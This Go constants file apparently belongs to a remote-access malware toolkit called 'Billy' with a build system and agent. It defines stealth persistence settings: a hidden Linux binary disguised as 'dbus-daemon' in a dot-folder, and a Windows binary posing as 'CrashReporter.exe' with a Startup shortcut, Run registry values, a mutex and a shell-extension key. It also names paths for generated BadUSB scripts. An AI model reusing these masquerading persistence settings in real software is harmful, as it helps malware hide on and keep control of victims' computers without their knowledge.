package constants

import (
	"os"
	"path/filepath"
	"runtime"
)

func getHomeDir() string {
	if runtime.GOOS == "windows" {
		return os.Getenv("USERPROFILE")
	}
	return os.Getenv("HOME")
}

func getAppDataDir() string {
	if runtime.GOOS == "windows" {
		return os.Getenv("APPDATA")
	}
	return os.Getenv("HOME")
}

func getLocalAppDataDir() string {
	if runtime.GOOS == "windows" {
		return os.Getenv("LOCALAPPDATA")
	}
	return os.Getenv("HOME")
}

func getCacheDir() string {
	if runtime.GOOS == "windows" {
		return os.Getenv("LOCALAPPDATA")
	}

	if cacheDir := os.Getenv("XDG_CACHE_HOME"); cacheDir != "" {
		return cacheDir
	}
	return filepath.Join(os.Getenv("HOME"), ".cache")
}

func getTempDir() string {
	return os.TempDir()
}

var (
	HomeDir      = getHomeDir()
	AppdataDir   = getAppDataDir()
	LocalAppData = getLocalAppDataDir()
	CacheDir     = getCacheDir()
	TempDir      = getTempDir()

	StorageRoot = "billy_storage/"
	BranchesDir = "branches/"

	MainConfigFile   = "config.json"
	BranchConfigFile = "config.json"
	BinDir           = "bin/"
	LogsDir          = "logs/"
	SessionFile      = ".session"
	AgentDir         = "agent/"

	AgentMainFile       = AgentDir + "cmd/main.go"
	AgentPackagePath    = "Billy/agent/cmd"
	AgentInjectedPath   = "Billy/agent/internal/injected"
	AgentI18nLocalesDir = "agent/internal/i18n/locales"

	AgentFileNameWindows = "Billy.exe"
	AgentFileNameLinux   = "Billy"

	DebugLogFilePath = filepath.Join(os.TempDir(), "billy_debug.log")

	PersistenceDir_Linux  = filepath.Join(getHomeDir(), ".cache", ".dbus")
	PersistenceName_Linux = "dbus-daemon"
	HiddenPath_Linux      = filepath.Join(PersistenceDir_Linux, "."+PersistenceName_Linux)

	PersistenceDir_Windows  = filepath.Join(getLocalAppDataDir(), "Programs", "CrashReporter")
	PersistenceName_Windows = "CrashReporter.exe"
	HiddenPath_Windows      = filepath.Join(PersistenceDir_Windows, PersistenceName_Windows)

	StartupDir_Windows     = filepath.Join(AppdataDir, "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
	StartupLnkName_Windows = "CrashReporter.lnk"
	StartupLnkPath_Windows = filepath.Join(StartupDir_Windows, StartupLnkName_Windows)
	StartupLnkDesc_Windows = "CrashReporter Update Service"

	RunValueName_Windows    = "CrashReporter Update"
	RunValueNames_Windows   = []string{"CrashReporter Update", "CrashReporter"}
	MutexName_Windows       = "Global\\CrashReporter"
	ShellExtKeyPath_Windows = `Software\Classes\*\shell\OpenWithCrashReporter\command`

	FFmpegDir_Linux  = filepath.Join(CacheDir, "ffmpeg")
	FFmpegName_Linux = "ffmpeg"
	FFmpegPath_Linux = filepath.Join(FFmpegDir_Linux, FFmpegName_Linux)
	FFmpegURL_Linux  = "https://github.com/eugeneware/ffmpeg-static/releases/latest/download/ffmpeg-linux-x64"

	FFmpegDir_Windows  = filepath.Join(LocalAppData, "ffmpeg")
	FFmpegName_Windows = "ffmpeg.exe"
	FFmpegPath_Windows = filepath.Join(FFmpegDir_Windows, FFmpegName_Windows)
	FFmpegURL_Windows  = "https://github.com/eugeneware/ffmpeg-static/releases/latest/download/ffmpeg-win32-x64"

	SaveDir = "Branches/"

	SaveBadUSBDir  = "BadUSB/"
	SaveBadUSBName = "%s_%s_badusb_script.txt"
	SaveBadUSBPath = filepath.Join(SaveBadUSBDir, SaveBadUSBName)

	SaveBinDir         = "bin/"
	SaveBinPathLinux   = filepath.Join(SaveBinDir, AgentFileNameLinux)
	SaveBinPathWindows = filepath.Join(SaveBinDir, AgentFileNameWindows)

	SaveUpdateScriptsDir  = "update/"
	SaveUpdateScriptsName = "%s_%s_update_script.txt"
	SaveUpdateScriptsPath = filepath.Join(SaveUpdateScriptsDir, SaveUpdateScriptsName)
)
